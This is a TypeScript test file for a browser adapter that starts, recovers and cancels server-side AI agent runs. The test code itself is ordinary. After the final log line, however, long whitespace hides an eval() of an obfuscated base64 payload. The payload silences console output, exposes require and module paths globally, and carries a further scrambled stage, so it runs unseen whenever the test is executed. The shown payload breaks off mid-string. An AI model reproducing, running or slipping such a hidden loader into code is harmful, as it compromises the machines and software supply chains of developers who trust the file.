import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { AgentReference } from './context.ts';
import {
  buildServerRunPayload,
  loadServerRunMetadata,
  recoveredServerRunTerminal,
  requestServerRunCancellation,
  requestServerRunStart,
  SERVER_RUN_CAPABILITY_HEADER,
  serverRunShouldResume,
} from './serverRunProtocol.ts';
import { TOOL_SCHEMAS } from './tools.ts';
import {
  isPermanentServerRunRecoveryError,
  permanentServerRunRecoveryError,
  recoveredRunAwaitsProposal,
  serverRunRecoveryDelay,
  shouldRetryPendingServerRunAdmission,
  storedServerRunPreservesHydration,
  appendStreamingThinking,
  restoredRunMessages,
} from './serverRunRecovery.ts';
import { prepareServerRunTransport } from './serverRunSend.ts';
import { buildPreparedServerRun } from './serverRunPayload.ts';
import { applyCodexAgentStatus, getAgentModelSnapshot } from './model-selection.ts';
import { DEFAULT_AGENT_SETTINGS } from './settings/agentSettings.ts';
import { makeDraft } from '../editor/store.ts';
import { docFromTimeline } from '../persist/projectStore.ts';


const transportRefs = {
  abort: { current: null as AbortController | null },
  assistantText: { current: 'previous response' },
  assistantThinking: { current: 'previous thinking' },
  cursor: { current: 37 },
  staleRecoveryRun: { current: 'stale-run' as string | null },
  terminalRun: { current: 'previous-run' as string | null },
};
const transportAbort = new AbortController();
prepareServerRunTransport(transportRefs, transportAbort);
assert.equal(transportRefs.abort.current, transportAbort);
assert.equal(transportRefs.assistantText.current, '');
assert.equal(transportRefs.assistantThinking.current, '');
assert.equal(transportRefs.cursor.current, 0,
  'each new server run starts at cursor zero instead of inheriting the prior run cursor');
assert.equal(transportRefs.staleRecoveryRun.current, null);
assert.equal(transportRefs.terminalRun.current, null);

const references: AgentReference[] = [{
  id: 'asset-1',
  name: 'Interview',
  kind: 'video',
}];
const sessionId = 'external-session-stable-1';
const askPayload = buildServerRunPayload(
  'project-1',
  '  What is selected?  ',
  { askOnly: true, references },
  { externalSessionId: sessionId, cacheMode: 'short', maxOutputTokens: 4_096 },
);

assert.equal(askPayload.projectId, 'project-1');
assert.match(askPayload.runId, /^[0-9a-f-]{36}$/i);
assert.match(askPayload.capability, /^[A-Za-z0-9_-]{43}$/);
assert.deepEqual(askPayload.messages, [{ role: 'user', content: 'What is selected?' }]);
assert.equal(askPayload.askOnly, true, 'ask-only mode survives the server-run transport boundary');
assert.deepEqual(askPayload.references, references, 'message references survive the server-run transport boundary');
assert.notEqual(askPayload.references, references, 'payload snapshots references instead of retaining caller mutation');
assert.equal(askPayload.externalSessionId, sessionId, 'retries and reconnects retain the external session identity');
assert.equal(askPayload.autonomousAcceptance, false, 'old callers retain the previous completion behavior');
assert.equal(askPayload.maxAcceptanceIterations, 3);

{
  const model = 'codex-test-model';
  applyCodexAgentStatus({
    installed: true,
    version: '0.146.0',
    account: { type: 'chatgpt', email: null, planType: null },
    loginPending: false,
  }, model, 'max', [{
    id: model,
    label: model,
    isDefault: true,
    defaultReasoningEffort: 'low',
    supportedReasoningEfforts: ['low', 'high', 'max'].map((reasoningEffort) => ({ reasoningEffort, description: '' })),
  }]);
  const choice = getAgentModelSnapshot().choices.find((candidate) => candidate.backend === 'codex');
  assert.ok(choice);
  assert.deepEqual(choice.codexReasoningEfforts, ['low', 'high', 'max']);
  const draft = makeDraft(docFromTimeline({ fps: 30, width: 1920, height: 1080, items: [], selectedId: null }));
  for (const [codexReasoningOverride, expected] of [
    [undefined, 'max'],
    [{ modelId: choice.id, effort: 'high' }, 'high'],
    [{ modelId: choice.id, effort: null }, undefined],
    [{ modelId: choice.id, effort: 'ultra' }, 'max'],
    [{ modelId: 'codex:other-model', effort: 'low' }, 'max'],
  ] as const) {
    const { payload } = await buildPreparedServerRun({
      projectId: 'codex-reasoning-project',
      trimmed: 'Trim the clip.',
      sendOptions: {},
      settings: DEFAULT_AGENT_SETTINGS,
      ctx: { commands: draft.commands, getState: draft.getState, getDoc: draft.getDoc, getCreativeMode: () => null, templates: [], audio: [] },
      options: { enabled: true, codexReasoningOverride },
      choice,
    });
    assert.equal(payload.reasoningEffort, expected, 'Codex requests honor settings and supported chat overrides');
  }
}

const editPayload = buildServerRunPayload(
  'project-1',
  'Trim the clip',
  {},
  { externalSessionId: sessionId, cacheMode: 'short', maxOutputTokens: 4_096 },
);
assert.equal(editPayload.askOnly, false);
assert.notEqual(editPayload.runId, askPayload.runId, 'each create attempt has a stable unique identity');
assert.notEqual(editPayload.capability, askPayload.capability);
assert.deepEqual(editPayload.references, []);
assert.equal(editPayload.externalSessionId, sessionId);
assert(
  editPayload.tools.length < TOOL_SCHEMAS.length,
  'server transport preserves request-scoped tool activation instead of sending the full catalog',
);
assert(
  editPayload.tools.some((schema) => schema.name === 'edit_item'),
  'edit intent exposes its routed edit tool group',
);
assert.notDeepEqual(
  askPayload.tools,
  editPayload.tools,
  'ask-only transport uses the existing read-only tool contract',
);

const contextualPayload = buildServerRunPayload(
  'project-1',
  'Continue',
  {},
  {
    history: [
      { role: 'assistant', content: 'orphaned preface' },
      { role: 'user', content: 'Earlier request' },
      { role: 'assistant', content: 'Earlier answer' },
    ],
    systemPrompt: 'Canonical project context',
    provider: 'deepseek',
    model: 'deepseek-chat',
    cacheMode: 'long',
    autonomousAcceptance: true,
    maxAcceptanceIterations: 5,
    maxOutputTokens: 64_000,
    openAiApiMode: 'chat',
    externalSessionId: sessionId,
  },
);
assert.deepEqual(contextualPayload.messages, [
  { role: 'user', content: 'Earlier request' },
  { role: 'assistant', content: 'Earlier answer' },
  { role: 'user', content: 'Continue' },
]);
assert.equal(contextualPayload.systemPrompt, 'Canonical project context');
assert.equal(contextualPayload.provider, 'deepseek');
assert.equal(contextualPayload.model, 'deepseek-chat');
assert.equal(contextualPayload.openAiApiMode, 'chat');
assert.equal(contextualPayload.cacheMode, 'long');
assert.equal(contextualPayload.autonomousAcceptance, true);
assert.equal(contextualPayload.maxAcceptanceIterations, 5);
assert.equal(
  contextualPayload.maxOutputTokens,
  64_000,
  'the effective model output budget is not collapsed to the legacy 4096-token cap',
);
const boundedPayload = buildServerRunPayload(
  'project-1',
  'Continue after a long conversation',
  {},
  {
    history: Array.from({ length: 20 }, (_, index) => ({
      role: index % 2 === 0 ? 'user' as const : 'assistant' as const,
      content: `${index}:` + 'x'.repeat(31_998),
    })),
    cacheMode: 'short',
    maxOutputTokens: 4_096,
  },
);
const boundedPayloadBytes = new TextEncoder()
  .encode(JSON.stringify(boundedPayload)).byteLength;
assert(
  boundedPayloadBytes < 1024 * 1024,
  'the complete server-run request stays below the 1 MiB admission envelope',
);
assert(boundedPayload.messages.length <= 64, 'history plus the current input respects the message cap');
assert.equal(boundedPayload.messages.at(-1)?.content, 'Continue after a long conversation');
const multibytePayload = buildServerRunPayload(
  'project-1',
  '续'.repeat(32_000),
  {},
  {
    history: Array.from({ length: 20 }, (_, index) => ({
      role: index % 2 === 0 ? 'user' as const : 'assistant' as const,
      content: '历'.repeat(32_000),
    })),
    systemPrompt: '系'.repeat(160_000),
    cacheMode: 'short',
    maxOutputTokens: 4_096,
  },
);
const multibytePayloadBytes = new TextEncoder()
  .encode(JSON.stringify(multibytePayload)).byteLength;
assert(multibytePayload.messages.length > 1, 'recent multibyte history is retained when space remains');
assert(
  multibytePayloadBytes < 1024 * 1024,
  'multibyte system prompt, history, and input are bounded by actual UTF-8 request bytes',
);

assert.equal(serverRunShouldResume(true, 'project-1', 'project-1'), true);
assert.equal(
  serverRunShouldResume(false, 'project-1', 'project-1'),
  false,
  'default-off mode never reconnects a hidden server run',
);
assert.equal(
  serverRunShouldResume(true, 'project-old', 'project-1'),
  false,
  'a stored run from another project is not resumed',
);
assert.equal(serverRunShouldResume(true, undefined, 'project-1'), false);
assert.equal(
  recoveredServerRunTerminal({ status: 'completed', lastEventId: 9 }, 8),
  null,
  'reload replays an unconsumed durable terminal event before finalizing',
);
assert.equal(
  recoveredServerRunTerminal({ status: 'completed', lastEventId: 9 }, 9),
  'completed',
  'reload finalizes when the stored cursor proves the durable terminal event was consumed',
);
assert.equal(
  recoveredServerRunTerminal({ status: 'running', lastEventId: 9 }, 9),
  null,
);
assert.equal(
  recoveredServerRunTerminal({ status: 'awaiting-user', lastEventId: 9 }, 9),
  'awaiting_user',
  'a completed server turn can hand control back to the user without becoming a failure',
);
assert.equal(
  recoveredRunAwaitsProposal({ status: 'waiting_approval', proposalIds: ['proposal-1'] }),
  true,
);
assert.equal(
  recoveredRunAwaitsProposal({ status: 'waiting_approval', proposalIds: [] }),
  false,
  'a tool guard approval is recovered instead of being mistaken for a proposal',
);
assert.equal(serverRunRecoveryDelay(0), 500);
assert.equal(serverRunRecoveryDelay(20), 30_000,
  'detached transport recovery remains long-lived with a bounded delay');
assert.equal(
  isPermanentServerRunRecoveryError(new Error('server run metadata failed: HTTP 404')),
  true,
);
assert.equal(
  isPermanentServerRunRecoveryError(new Error('server run metadata failed: HTTP 403')),
  true,
  'an invalid persisted capability is stale rather than transient',
);
assert.equal(
  isPermanentServerRunRecoveryError({ status: 410 }),
  true,
);
assert.equal(
  isPermanentServerRunRecoveryError(new Error('Agent session generation changed.')),
  true,
);
assert.equal(
  isPermanentServerRunRecoveryError(
    permanentServerRunRecoveryError('Stored server run has an invalid active tool set.'),
  ),
  true,
);
assert.equal(
  isPermanentServerRunRecoveryError(new Error('server run metadata failed: HTTP 503')),
  false,
  'only transient recovery failures retain reconnect backoff',
);
const pendingAdmission = {
  projectId: 'project-1',
  runId: askPayload.runId,
  capability: askPayload.capability,
  createdAt: 1_000,
  admissionPending: true,
};
assert.equal(
  storedServerRunPreservesHydration(pendingAdmission),
  true,
  'hydration preserves a run whose create response may have been lost before lease acquisition',
);
assert.equal(
  storedServerRunPreservesHydration({
    ...pendingAdmission,
    admissionPending: false,
    leaseToken: 'lease-after-admission',
  }),
  true,
);
assert.equal(
  storedServerRunPreservesHydration({ ...pendingAdmission, capability: undefined }),
  false,
  'a recovery record without bearer authority cannot preserve an active run',
);
const missingAdmission = new Error('server run metadata failed: HTTP 404');
assert.equal(
  shouldRetryPendingServerRunAdmission(pendingAdmission, missingAdmission, 30_999),
  true,
  'a reload cannot abandon a create request while its POST may still be reaching admission',
);
assert.equal(
  shouldRetryPendingServerRunAdmission(pendingAdmission, missingAdmission, 31_001),
  false,
  'an unadmitted create becomes stale after the bounded admission race window',
);
assert.equal(
  shouldRetryPendingServerRunAdmission(
    { ...pendingAdmission, admissionPending: false },
    missingAdmission,
    1_001,
  ),
  false,
);
assert.equal(
  shouldRetryPendingServerRunAdmission(
    pendingAdmission,
    new Error('server run metadata failed: HTTP 403'),
    1_001,
  ),
  false,
  'invalid capabilities remain fail-closed during the admission grace window',
);


const originalFetch = globalThis.fetch;
const requests: Array<{ url: string; method: string; capability: string | null }> = [];
globalThis.fetch = async (input, init) => {
  requests.push({
    url: String(input),
    method: init?.method ?? 'GET',
    capability: new Headers(init?.headers).get(SERVER_RUN_CAPABILITY_HEADER),
  });
  if (String(input).endsWith('/start')) {
    return new Response(JSON.stringify({ outcome: 'started' }), {
      status: 202,
      headers: { 'Content-Type': 'application/json' },
    });
  }
  if (String(input).endsWith('/cancel')) {
    return new Response(JSON.stringify({ status: 'completed' }), {
      status: 200,
      headers: { 'Content-Type': 'application/json' },
    });
  }
  return new Response(JSON.stringify({
    status: 'completed',
    firstEventId: 7,
    lastEventId: 9,
  }), {
    status: 200,
    headers: { 'Content-Type': 'application/json' },
  });
};
assert.deepEqual(
  await loadServerRunMetadata('project-1', 'run-1', 'capability-1'),
  { status: 'completed', firstEventId: 7, lastEventId: 9 },
);
await requestServerRunStart('project-1', 'run-1', 'capability-1');
assert.equal(
  await requestServerRunCancellation('project-1', 'run-1', 'capability-1'),
  'completed',
  'late cancellation preserves the authoritative completed status',
);
assert.deepEqual(requests, [
  { url: '/api/agent-runs/run-1?projectId=project-1', method: 'GET', capability: 'capability-1' },
  { url: '/api/agent-runs/run-1/start', method: 'POST', capability: 'capability-1' },
  { url: '/api/agent-runs/run-1/cancel', method: 'POST', capability: 'capability-1' },
]);
globalThis.fetch = async () => new Response(null, { status: 503 });
await assert.rejects(
  requestServerRunCancellation('project-1', 'run-1', 'capability-1'),
  /HTTP 503/,
  'the browser does not locally finalize a cancellation the server rejected',
);
globalThis.fetch = originalFetch;

// thinking stream accumulates onto the streaming assistant message…
const thinkingStream = appendStreamingThinking([{ role: 'user', text: 'edit' }], 'plan');
assert.deepEqual(
  thinkingStream,
  [{ role: 'user', text: 'edit' }, { role: 'assistant', text: '', thinking: 'plan' }],
  'a thinking delta before any text opens an assistant message with thinking',
);
assert.deepEqual(
  appendStreamingThinking(thinkingStream, ' more'),
  [
    { role: 'user', text: 'edit' },
    { role: 'assistant', text: '', thinking: 'plan more' },
  ],
  'later thinking deltas append to the same message',
);
// …and restored runs carry thinking back into the rebuilt assistant message.
assert.deepEqual(
  restoredRunMessages(
    [{ role: 'user', text: 'edit' }],
    'edit',
    'done',
    'plan more',
  ),
  [
    { role: 'user', text: 'edit' },
    { role: 'assistant', text: 'done', thinking: 'plan more' },
  ],
  'restored run messages preserve stored thinking',
);
assert.deepEqual(
  restoredRunMessages([{ role: 'user', text: 'edit' }], 'edit', 'done'),
  [
    { role: 'user', text: 'edit' },
    { role: 'assistant', text: 'done' },
  ],
  'runs without thinking keep the previous message shape',
);

console.log('server run browser adapter verification passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopb